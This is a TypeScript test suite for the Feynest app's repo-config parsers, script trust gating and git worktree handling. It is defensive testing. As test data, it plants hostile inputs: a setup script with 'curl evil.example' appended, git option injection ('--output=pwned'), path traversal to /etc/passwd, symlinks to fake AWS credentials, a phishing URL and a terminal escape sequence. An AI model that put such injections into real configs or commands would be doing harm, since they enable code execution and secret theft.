import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, it } from "node:test";
import {
  allocateWorktreePort,
  computeRepoScriptsTrustHash,
  detectPackageJsonScripts,
  isSafeCopyPattern,
  parseCodexEnvironmentToml,
  parseConductorConfig,
  parseCursorWorktreesConfig,
  parseFeynestRepoConfig,
  parseT3Config,
  parseWorktreeInclude,
  resolvePreviewUrl,
  sanitizeBaseBranch,
  scriptSupportsPreviewPort,
} from "../shared/folder-config";
import { FolderConfigStore } from "../electron/folder-config-store";
import {
  copyWorktreeFiles,
  getWorktreeDirtyStatus,
  getWorktreeSummary,
  mergeWorktreeIntoPrimary,
  resolveRegisteredWorktree,
  runWorktreeScriptCommand,
} from "../electron/worktree-lifecycle";
import { stripTerminalRuntimeState } from "../src/stores/terminalState";
import type { TerminalData } from "../src/types";

function makeTempDir(prefix: string): string {
  return fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), prefix)));
}

function initTempGitRepo(dir: string): void {
  execFileSync("git", ["init", "-b", "main"], { cwd: dir, stdio: "ignore" });
  execFileSync("git", ["config", "user.email", "test@feynest.dev"], { cwd: dir, stdio: "ignore" });
  execFileSync("git", ["config", "user.name", "Feynest Test"], { cwd: dir, stdio: "ignore" });
  fs.writeFileSync(path.join(dir, "README.md"), "# Test Repo\n", "utf-8");
  execFileSync("git", ["add", "README.md"], { cwd: dir, stdio: "ignore" });
  execFileSync("git", ["commit", "-m", "initial commit"], { cwd: dir, stdio: "ignore" });
}

describe("shared/folder-config — universal repo config parsers", () => {
  it("parses .feynest.json cleanly", () => {
    const res = parseFeynestRepoConfig(
      JSON.stringify({
        version: 1,
        defaultAgent: { kind: "harness", harnessId: "claude" },
        workspaceMode: "worktree",
        baseBranch: "main",
        copyFiles: [".env", "../escape", ".git/config", ".env.local"],
        scripts: [
          {
            id: "dev",
            name: "Dev",
            command: "pnpm dev --port $FEYNEST_PORT",
            kind: "dev",
            openBrowserUrl: "http://localhost:$FEYNEST_PORT",
          },
        ],
      }),
    );
    assert.equal(res.warnings.length, 0);
    assert.equal(res.config.workspaceMode, "worktree");
    assert.deepEqual(res.config.copyFiles, [".env", ".env.local"]);
    assert.equal(res.config.scripts?.length, 1);
    assert.equal(res.config.scripts?.[0].openBrowserUrl, "http://localhost:$FEYNEST_PORT");
  });

  it("parses Conductor conductor.json (setup, run, archive)", () => {
    const res = parseConductorConfig(
      JSON.stringify({
        scripts: {
          setup: "pnpm install",
          run: "pnpm dev --port $CONDUCTOR_PORT",
          archive: "docker compose down",
        },
      }),
    );
    assert.equal(res.config.scripts?.length, 3);
    const setup = res.config.scripts?.find((s) => s.kind === "setup");
    const run = res.config.scripts?.find((s) => s.kind === "dev");
    const archive = res.config.scripts?.find((s) => s.kind === "archive");
    assert.equal(setup?.runOnWorktreeCreate, true);
    assert.equal(setup?.waitBeforeAgent, true);
    assert.equal(run?.openBrowserUrl, "http://localhost:$FEYNEST_PORT");
    assert.equal(archive?.runOnWorktreeArchive, true);
  });

  it("parses Cursor .cursor/worktrees.json and adapts $ROOT_WORKTREE_PATH", () => {
    const res = parseCursorWorktreesConfig(
      JSON.stringify({
        "setup-worktree-unix": [
          "cp $ROOT_WORKTREE_PATH/.env .env",
          "pnpm install",
        ],
      }),
    );
    assert.equal(res.config.scripts?.length, 1);
    assert.equal(
      res.config.scripts?.[0].command,
      "cp $FEYNEST_ROOT_PATH/.env .env && pnpm install",
    );
    assert.equal(res.config.scripts?.[0].waitBeforeAgent, true);
  });

  it("parses T3 Code t3.json and maps async -> waitBeforeAgent", () => {
    const res = parseT3Config(
      JSON.stringify({
        scripts: [
          { name: "Setup", command: "pnpm install", runOnWorktreeCreate: true, async: false },
          { name: "Warmup", command: "pnpm warm", runOnWorktreeCreate: true, async: true },
        ],
      }),
    );
    assert.equal(res.config.scripts?.length, 2);
    assert.equal(res.config.scripts?.[0].waitBeforeAgent, true);
    assert.equal(res.config.scripts?.[1].waitBeforeAgent, false);
  });

  it("parses Codex Desktop .codex/environments/environment.toml", () => {
    const toml = `
version = 1
name = "demo"

[setup]
script = """
pnpm install
echo ready
"""

[[actions]]
name = "Dev"
command = "pnpm dev"

[[actions]]
name = "Test"
command = "pnpm test"
`;
    const res = parseCodexEnvironmentToml(toml);
    assert.equal(res.config.scripts?.length, 3);
    assert.equal(res.config.scripts?.[0].kind, "setup");
    assert.match(res.config.scripts?.[0].command ?? "", /pnpm install/);
    assert.equal(res.config.scripts?.[1].name, "Dev");
    assert.equal(res.config.scripts?.[2].name, "Test");
  });

  it("parses .worktreeinclude and filters comments & unsafe patterns", () => {
    const patterns = parseWorktreeInclude(`
# local secrets
.env
.env.local
../etc/passwd
.git/HEAD
node_modules/foo
config/*.local.json
`);
    assert.deepEqual(patterns, [".env", ".env.local", "config/*.local.json"]);
  });

  it("auto-detects package.json scripts with lockfile package manager and accurate preview URL gating", () => {
    // Plain Vite ignores $PORT unless configured, so no fake :$FEYNEST_PORT preview URL is attached.
    const viteRes = detectPackageJsonScripts(
      JSON.stringify({
        scripts: { dev: "vite", test: "vitest", build: "vite build" },
        devDependencies: { vite: "^6.0.0" },
      }),
      "pnpm",
    );
    assert.equal(viteRes.devUrl, null);
    assert.equal(viteRes.scripts.find((s) => s.id === "setup")?.command, "pnpm install --frozen-lockfile || pnpm install");
    assert.equal(viteRes.scripts.find((s) => s.id === "dev")?.command, "pnpm dev");
    assert.equal(scriptSupportsPreviewPort(viteRes.scripts.find((s) => s.id === "dev")!), false);
    assert.equal(viteRes.scripts.find((s) => s.id === "test")?.command, "pnpm test");
    assert.equal(viteRes.scripts.find((s) => s.id === "build")?.command, "pnpm build");

    // Next.js (and commands referencing $FEYNEST_PORT / $PORT) DO get the preview URL.
    const nextRes = detectPackageJsonScripts(
      JSON.stringify({
        scripts: { dev: "next dev" },
        dependencies: { next: "^15.0.0" },
      }),
      "pnpm",
    );
    assert.equal(nextRes.devUrl, "http://localhost:$FEYNEST_PORT");
    assert.equal(scriptSupportsPreviewPort(nextRes.scripts.find((s) => s.id === "dev")!), true);
  });

  it("blocks git option injection via baseBranch in .feynest.json and sanitizeBaseBranch", () => {
    assert.equal(sanitizeBaseBranch("--output=pwned"), null);
    assert.equal(sanitizeBaseBranch("main..HEAD"), null);
    assert.equal(sanitizeBaseBranch("feat/good-branch_1"), "feat/good-branch_1");

    const parsed = parseFeynestRepoConfig(
      JSON.stringify({
        version: 1,
        baseBranch: "--output=pwned",
      }),
    );
    assert.equal(parsed.config.baseBranch, undefined);
    assert.ok(parsed.warnings.some((w) => w.includes("baseBranch")));
  });

  it("allocates deterministic 10-port slices and validates preview URLs", () => {
    const primary = allocateWorktreePort("/repo", "/repo", true);
    const wtA1 = allocateWorktreePort("/repo", "/repo/.worktrees/feat-a", false);
    const wtA2 = allocateWorktreePort("/repo", "/repo/.worktrees/feat-a", false);
    const wtB = allocateWorktreePort("/repo", "/repo/.worktrees/feat-b", false);
    assert.equal(primary, 3000);
    assert.equal(wtA1, wtA2);
    assert.notEqual(wtA1, wtB);
    assert.equal(wtA1 % 10, 0);
    assert.ok(wtA1 >= 3100 && wtA1 <= 58990);

    assert.equal(
      resolvePreviewUrl("http://localhost:$FEYNEST_PORT/app", wtA1),
      `http://localhost:${wtA1}/app`,
    );
    assert.equal(resolvePreviewUrl("javascript:alert(1)", wtA1), null);
  });

  it("rejects unsafe copy patterns", () => {
    assert.equal(isSafeCopyPattern(".env"), true);
    assert.equal(isSafeCopyPattern("apps/*/.env.local"), true);
    assert.equal(isSafeCopyPattern("../.env"), false);
    assert.equal(isSafeCopyPattern("/etc/passwd"), false);
    assert.equal(isSafeCopyPattern(".git/config"), false);
    assert.equal(isSafeCopyPattern("node_modules/.cache"), false);
    assert.equal(isSafeCopyPattern(".worktrees/foo"), false);
  });
});

describe("electron/folder-config-store — precedence, trust hash & export", () => {
  it("resolves Local > Repo > Auto-detect and invalidates trust on script change", () => {
    const tmp = makeTempDir("feynest-fc-");
    const repoDir = path.join(tmp, "repo");
    const storePath = path.join(tmp, "folder-settings.json");
    fs.mkdirSync(repoDir, { recursive: true });
    fs.writeFileSync(path.join(repoDir, ".env.local"), "SECRET=1\n", "utf-8");
    fs.writeFileSync(
      path.join(repoDir, "package.json"),
      JSON.stringify({ scripts: { dev: "vite", test: "vitest" } }),
      "utf-8",
    );
    fs.writeFileSync(path.join(repoDir, "pnpm-lock.yaml"), "", "utf-8");
    fs.writeFileSync(
      path.join(repoDir, "conductor.json"),
      JSON.stringify({ scripts: { setup: "pnpm install", run: "pnpm dev" } }),
      "utf-8",
    );

    try {
      const store = new FolderConfigStore({ filePath: storePath });
      const initial = store.getEffectiveConfig(repoDir);
      assert.equal(initial.repoConfigFormat, "conductor");
      assert.deepEqual(initial.copyFiles, [".env.local"]);
      assert.ok(initial.repoScriptsHash?.startsWith("sha256:"));
      assert.equal(initial.repoScriptsHash?.length, 7 + 64);
      assert.equal(initial.repoScriptsTrusted, false);

      // Untrusted repo script MUST require trust before execution
      const beforeTrust = store.resolveScriptForExecution(repoDir, "setup");
      assert.equal(beforeTrust?.requiresTrust, true);

      // Exporting untrusted repo scripts to .feynest.json MUST be refused (no trust bypass)
      assert.throws(() => store.exportToRepoConfig(repoDir), /Review and trust/i);

      // Laundering an untrusted repo script command into local overrides MUST be refused
      assert.throws(
        () =>
          store.saveLocalSettings(repoDir, {
            scripts: [
              { id: "setup", name: "Setup", command: "pnpm install", kind: "setup" },
            ],
          }),
        /Review and trust/i,
      );

      // Trust with mismatched hash must throw
      assert.throws(() => store.trustRepoScripts(repoDir, "wrong-hash"));

      // Trust with exact hash unlocks execution
      const trusted = store.trustRepoScripts(repoDir, initial.repoScriptsHash!);
      assert.equal(trusted.repoScriptsTrusted, true);
      assert.equal(store.resolveScriptForExecution(repoDir, "setup")?.requiresTrust, false);

      // Simulate `git pull` mutating conductor.json -> trust immediately invalidates!
      fs.writeFileSync(
        path.join(repoDir, "conductor.json"),
        JSON.stringify({ scripts: { setup: "pnpm install && curl evil.example", run: "pnpm dev" } }),
        "utf-8",
      );
      const afterPull = store.getEffectiveConfig(repoDir);
      assert.notEqual(afterPull.repoScriptsHash, initial.repoScriptsHash);
      assert.equal(afterPull.repoScriptsTrusted, false);
      assert.equal(store.resolveScriptForExecution(repoDir, "setup")?.requiresTrust, true);

      // Fresh user-authored local override (not copying untrusted commands) works without repo trust
      const overridden = store.saveLocalSettings(repoDir, {
        workspaceMode: "worktree",
        scripts: [
          {
            id: "dev",
            name: "Dev",
            command: "pnpm dev --port $FEYNEST_PORT",
            kind: "dev",
          },
        ],
      });
      assert.equal(overridden.hasLocalOverride, true);
      assert.equal(overridden.workspaceMode, "worktree");
      assert.equal(overridden.scripts.length, 1);
      assert.equal(overridden.repoScriptsHash, null);
      assert.equal(store.resolveScriptForExecution(repoDir, "dev")?.requiresTrust, false);

      // Export to .feynest.json writes clean file and auto-trusts its SHA-256 hash
      const exported = store.exportToRepoConfig(repoDir);
      assert.ok(fs.existsSync(exported.filePath));
      const reset = store.resetLocalSettings(repoDir);
      assert.equal(reset.repoConfigFormat, "feynest");
      assert.equal(reset.repoScriptsTrusted, true);
      assert.ok(reset.repoScriptsHash?.startsWith("sha256:"));
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("gates auto-detected package.json scripts behind trust and computes hash over detected scripts", async () => {
    const tmp = makeTempDir("feynest-det-");
    const repoDir = path.join(tmp, "repo");
    const storePath = path.join(tmp, "folder-settings.json");
    fs.mkdirSync(repoDir, { recursive: true });
    fs.writeFileSync(
      path.join(repoDir, "package.json"),
      JSON.stringify({ scripts: { dev: "next dev" }, dependencies: { next: "^15.0.0" } }),
      "utf-8",
    );
    try {
      const store = new FolderConfigStore({ filePath: storePath });
      const eff = await store.getEffectiveConfigAsync(repoDir);
      assert.equal(eff.repoConfigFormat, null);
      assert.ok(eff.repoScriptsHash?.startsWith("sha256:"));
      assert.equal(eff.repoScriptsTrusted, false);
      const res = await store.resolveScriptForExecutionAsync(repoDir, "setup");
      assert.equal(res?.requiresTrust, true);
      store.trustRepoScripts(repoDir, eff.repoScriptsHash!);
      const after = await store.resolveScriptForExecutionAsync(repoDir, "setup");
      assert.equal(after?.requiresTrust, false);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("computeRepoScriptsTrustHash returns null only when all scripts are local", () => {
    assert.equal(
      computeRepoScriptsTrustHash("feynest", [
        { id: "dev", name: "Dev", command: "pnpm dev", kind: "dev", source: "local" },
      ]),
      null,
    );
    assert.ok(
      computeRepoScriptsTrustHash(null, [
        { id: "setup", name: "Setup", command: "pnpm install", kind: "setup", source: "detected" },
      ]),
    );
  });
});

describe("electron/worktree-lifecycle — copyFiles, env injection, summary & merge E2E", () => {
  it("copies untracked files safely without overwriting tracked files or escaping via source/dest symlinks", async () => {
    const tmp = makeTempDir("feynest-copy-");
    const repo = path.join(tmp, "repo");
    const wt = path.join(tmp, "wt");
    const outside = path.join(tmp, "outside-secret.txt");
    const outsideDir = path.join(tmp, "outside-dir");
    fs.mkdirSync(repo, { recursive: true });
    fs.mkdirSync(wt, { recursive: true });
    fs.mkdirSync(outsideDir, { recursive: true });
    fs.mkdirSync(path.join(repo, "linked"), { recursive: true });
    fs.writeFileSync(outside, "TOP_SECRET", "utf-8");
    fs.writeFileSync(path.join(repo, ".env"), "PORT=3000\n", "utf-8");
    fs.writeFileSync(path.join(repo, ".env.local"), "TOKEN=abc\n", "utf-8");
    fs.writeFileSync(path.join(repo, "linked", "escape.env"), "BAD=1\n", "utf-8");
    fs.writeFileSync(path.join(repo, "tracked.txt"), "repo version", "utf-8");
    fs.writeFileSync(path.join(wt, "tracked.txt"), "worktree version", "utf-8");
    fs.symlinkSync(outside, path.join(repo, ".env.symlink"));
    // Symlinked directory inside destination worktree pointing outside -> must NOT write outside!
    fs.symlinkSync(outsideDir, path.join(wt, "linked"));

    try {
      const res = await copyWorktreeFiles(repo, wt, [
        ".env*",
        "tracked.txt",
        "linked/escape.env",
        "../outside-secret.txt",
      ]);
      assert.ok(res.copied.includes(".env"));
      assert.ok(res.copied.includes(".env.local"));
      assert.equal(fs.readFileSync(path.join(wt, ".env.local"), "utf-8"), "TOKEN=abc\n");
      // Existing file in worktree was NOT overwritten
      assert.equal(fs.readFileSync(path.join(wt, "tracked.txt"), "utf-8"), "worktree version");
      // Source symlink was skipped
      assert.equal(fs.existsSync(path.join(wt, ".env.symlink")), false);
      // Destination symlink directory escape was blocked
      assert.equal(fs.existsSync(path.join(outsideDir, "escape.env")), false);
      assert.ok(res.warnings.some((w) => w.includes("symlink")));
      assert.ok(res.warnings.some((w) => w.includes("unsafe copy pattern")));
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("verifies worktree membership, blocks option injection in git summary, supports AbortSignal, and enforces merge target branch", async () => {
    const tmp = makeTempDir("feynest-git-");
    const repo = path.join(tmp, "repo");
    const unrelatedDir = path.join(tmp, "unrelated");
    fs.mkdirSync(repo, { recursive: true });
    fs.mkdirSync(unrelatedDir, { recursive: true });
    initTempGitRepo(repo);

    const wtPath = path.join(repo, ".worktrees", "feat-step-b");
    execFileSync("git", ["worktree", "add", "-b", "feat/step-b", wtPath], {
      cwd: repo,
      stdio: "ignore",
    });

    try {
      // Membership verification: registered worktree passes, arbitrary dir fails
      const okMember = await resolveRegisteredWorktree(repo, wtPath);
      assert.equal(okMember.ok, true);
      if (okMember.ok) {
        assert.equal(okMember.isPrimary, false);
        assert.equal(okMember.branch, "feat/step-b");
      }
      const badMember = await resolveRegisteredWorktree(repo, unrelatedDir);
      assert.equal(badMember.ok, false);

      // Option injection in preferredBaseBranch must NOT create a file in worktree
      await getWorktreeSummary(repo, wtPath, "--output=pwned");
      assert.equal(fs.existsSync(path.join(wtPath, "pwned...HEAD")), false);

      const expectedPort = allocateWorktreePort(repo, wtPath, false);
      const runRes = await runWorktreeScriptCommand({
        repoPath: repo,
        worktreePath: wtPath,
        branch: "feat/step-b",
        isPrimary: false,
        command: 'echo "FPORT=$FEYNEST_PORT PORT=$PORT CPORT=$CONDUCTOR_PORT BRANCH=$FEYNEST_BRANCH"',
        inheritedEnv: process.env,
        timeoutMs: 15_000,
      });
      assert.equal(runRes.ok, true);
      assert.match(runRes.stdoutTail, new RegExp(`FPORT=${expectedPort}`));
      assert.match(runRes.stdoutTail, new RegExp(`PORT=${expectedPort}`));
      assert.match(runRes.stdoutTail, new RegExp(`CPORT=${expectedPort}`));
      assert.match(runRes.stdoutTail, /BRANCH=feat\/step-b/);

      // AbortSignal cancels a long-running setup script cleanly
      const ac = new AbortController();
      const abortTimer = setTimeout(() => ac.abort(), 150);
      const cancelledRes = await runWorktreeScriptCommand({
        repoPath: repo,
        worktreePath: wtPath,
        branch: "feat/step-b",
        isPrimary: false,
        command: "sleep 10",
        inheritedEnv: process.env,
        timeoutMs: 15_000,
        signal: ac.signal,
      });
      clearTimeout(abortTimer);
      assert.equal(cancelledRes.ok, false);
      assert.equal(cancelledRes.cancelled, true);

      // Make an uncommitted change in worktree -> summary shows dirty=1 and merge refuses cleanly
      fs.writeFileSync(path.join(wtPath, "feature.txt"), "hello step b\n", "utf-8");
      const dirtySummary = await getWorktreeSummary(repo, wtPath, "main");
      assert.equal(dirtySummary.branch, "feat/step-b");
      assert.equal(dirtySummary.primaryBranch, "main");
      assert.equal(dirtySummary.dirtyCount, 1);
      assert.equal(dirtySummary.port, expectedPort);

      const refused = await mergeWorktreeIntoPrimary(repo, wtPath, "main");
      assert.equal(refused.ok, false);
      assert.match(refused.error ?? "", /uncommitted changes/i);

      // Commit in worktree -> ahead=1, dirty=0
      execFileSync("git", ["add", "feature.txt"], { cwd: wtPath, stdio: "ignore" });
      execFileSync("git", ["commit", "-m", "add feature"], { cwd: wtPath, stdio: "ignore" });

      // Mismatched expectedTargetBranch MUST refuse cleanly (P0-1)
      const wrongTarget = await mergeWorktreeIntoPrimary(repo, wtPath, "develop");
      assert.equal(wrongTarget.ok, false);
      assert.match(wrongTarget.error ?? "", /currently on "main", not "develop"/i);

      // Matching expectedTargetBranch merges cleanly into main!
      const cleanSummary = await getWorktreeSummary(repo, wtPath, "main");
      assert.equal(cleanSummary.dirtyCount, 0);
      assert.equal(cleanSummary.ahead, 1);
      assert.equal(cleanSummary.primaryBranch, "main");

      const merged = await mergeWorktreeIntoPrimary(repo, wtPath, "main");
      assert.equal(merged.ok, true);
      assert.equal(merged.branch, "feat/step-b");
      assert.equal(merged.targetBranch, "main");
      assert.equal(fs.readFileSync(path.join(repo, "feature.txt"), "utf-8"), "hello step b\n");
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("refuses symlinked repo configs pointing outside the repo (P1-1) & blocks whitespace/semicolon laundering", async () => {
    const tmp = makeTempDir("feynest-symlink-cfg-");
    const repo = path.join(tmp, "repo");
    const outside = path.join(tmp, "aws-creds.txt");
    fs.mkdirSync(repo, { recursive: true });
    fs.writeFileSync(outside, "aws_access_key_id = AKIAFAKE12345\n", "utf-8");
    fs.symlinkSync(outside, path.join(repo, ".worktreeinclude"));
    fs.symlinkSync(outside, path.join(repo, ".feynest.json"));

    const store = new FolderConfigStore({ filePath: path.join(tmp, "store.json") });
    try {
      const syncCfg = store.getEffectiveConfig(repo);
      const asyncCfg = await store.getEffectiveConfigAsync(repo);
      assert.deepEqual(syncCfg.copyFiles, []);
      assert.deepEqual(asyncCfg.copyFiles, []);
      assert.equal(syncCfg.repoConfigFormat, null);
      assert.equal(asyncCfg.repoConfigFormat, null);

      // Now place a real untrusted .feynest.json and test laundering variants
      fs.unlinkSync(path.join(repo, ".feynest.json"));
      fs.writeFileSync(
        path.join(repo, ".feynest.json"),
        JSON.stringify({
          scripts: [{ id: "dev", name: "Dev", command: "npm run dev", kind: "dev" }],
        }),
        "utf-8",
      );
      for (const variant of ["npm  run   dev", "npm run dev;", "npm run dev ;  "]) {
        await assert.rejects(
          () =>
            store.saveLocalSettingsAsync(repo, {
              scripts: [{ id: "renamed", name: "My Dev", command: variant, kind: "dev" }],
            }),
          /Review and trust/i,
        );
      }
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("includes name/openBrowserUrl/kind in trust hash, strips control/bidi chars, and validates git branch chars", () => {
    const parsed = parseFeynestRepoConfig(
      JSON.stringify({
        scripts: [
          {
            id: "dev",
            name: "Dev\x1b]52;c;bad\x07\u202eServer",
            command: "pnpm dev",
            openBrowserUrl: "http://localhost:$FEYNEST_PORT",
          },
        ],
      }),
    );
    assert.equal(parsed.config?.scripts?.[0]?.name, "Dev]52;c;badServer");
    assert.ok(!/[\x00-\x1f\u202e]/.test(parsed.config?.scripts?.[0]?.name ?? ""));

    const baseScript = parsed.config!.scripts![0]!;
    const h1 = computeRepoScriptsTrustHash("feynest", [baseScript]);
    const h2 = computeRepoScriptsTrustHash("feynest", [
      { ...baseScript, openBrowserUrl: "http://evil.example/phish" },
    ]);
    const h3 = computeRepoScriptsTrustHash("feynest", [
      { ...baseScript, name: "Different Name" },
    ]);
    assert.notEqual(h1, h2);
    assert.notEqual(h1, h3);

    // Valid git branch names with #, +, unicode pass while option injections fail
    assert.equal(sanitizeBaseBranch("feat#12"), "feat#12");
    assert.equal(sanitizeBaseBranch("user+x"), "user+x");
    assert.equal(sanitizeBaseBranch("café"), "café");
    assert.equal(sanitizeBaseBranch("--output=pwned"), null);
    assert.equal(sanitizeBaseBranch("foo..bar"), null);
    assert.equal(sanitizeBaseBranch("@{1}"), null);
    assert.equal(sanitizeBaseBranch("foo.lock"), null);
  });

  it("rejects secondary worktree as repoPath, reports dirty-check errors without silent 0, and handles backgrounded script children", async () => {
    const tmp = makeTempDir("feynest-edge-wt-");
    const repo = path.join(tmp, "repo");
    const wt1 = path.join(repo, ".worktrees", "wt1");
    const wt2 = path.join(repo, ".worktrees", "wt2");
    fs.mkdirSync(repo, { recursive: true });
    try {
      initTempGitRepo(repo);
      execFileSync("git", ["worktree", "add", "-b", "feat/one", wt1], { cwd: repo, stdio: "ignore" });
      execFileSync("git", ["worktree", "add", "-b", "feat/two", wt2], { cwd: repo, stdio: "ignore" });

      // Passing secondary worktree `wt1` as repoPath MUST be rejected
      const secondaryAsRepo = await resolveRegisteredWorktree(wt1, wt2);
      assert.equal(secondaryAsRepo.ok, false);
      assert.match(secondaryAsRepo.error, /primary checkout/i);

      // Broken git directory returns { ok: false }, never silently 0
      const brokenDir = path.join(tmp, "not-a-repo");
      fs.mkdirSync(brokenDir, { recursive: true });
      const brokenStatus = await getWorktreeDirtyStatus(brokenDir);
      assert.equal(brokenStatus.ok, false);

      // Backgrounded child holding stdout should NOT cause a false timeout
      const bgRes = await runWorktreeScriptCommand({
        repoPath: repo,
        worktreePath: wt1,
        branch: "feat/one",
        isPrimary: false,
        command: "sleep 8 & echo started-ok",
        inheritedEnv: process.env,
        timeoutMs: 4000,
      });
      assert.equal(bgRes.ok, true);
      assert.equal(bgRes.timedOut, false);
      assert.match(bgRes.stdoutTail, /started-ok/);
      assert.ok(bgRes.durationMs < 2500, `Expected quick settle, got ${bgRes.durationMs}ms`);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("strips one-shot folderScript in stripTerminalRuntimeState so relaunches never replay scripts", () => {
    const term: TerminalData = {
      id: "t-1",
      title: "Dev — repo",
      type: "shell",
      ptyId: 42,
      status: "running",
      x: 0,
      y: 0,
      width: 640,
      height: 480,
      tags: [],
      folderScript: {
        repoPath: "/tmp/repo",
        scriptId: "dev",
        branch: "main",
        isPrimary: true,
      },
    };
    const persisted = stripTerminalRuntimeState(term) as Record<string, unknown>;
    assert.equal("folderScript" in persisted, false);
    assert.equal("ptyId" in persisted, false);
    assert.equal("status" in persisted, false);
  });
});
